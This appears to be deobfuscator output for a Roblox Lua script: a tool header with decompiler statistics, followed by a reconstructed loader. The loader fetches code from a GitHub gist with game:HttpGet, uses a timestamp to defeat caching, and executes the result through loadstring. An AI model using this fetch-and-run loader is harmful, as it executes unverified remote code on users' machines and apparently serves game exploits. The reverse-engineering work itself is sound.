-- deobfuscated by Arena Deobfuscations (Hercules)
-- Static reconstruction; behavior and source equivalence are unverified.
-- Any names inferred by the Renamer are reading aids, not recovered originals.

-- Automatic Renamer: synthetic identifiers normalized (3 names; strings and comments preserved).
-- Decompiled by deobfhercules (Hercules VM path, v1 fallback)
-- Top-level: 153 instructions, 47 constants, 16 sub-protos
-- Raw bytecode: 11047 bytes
-- Candidate quality scores: v2=2889, v1=265

local var_1 = os["time"]()
local var_2 = game:HttpGet(("https://gist.githubusercontent.com/zxcv-5/284a01ef6f74a841793382f81353b8e4/raw?t=" .. var_1), true)
local var_3 = loadstring(var_2)
var_3()
return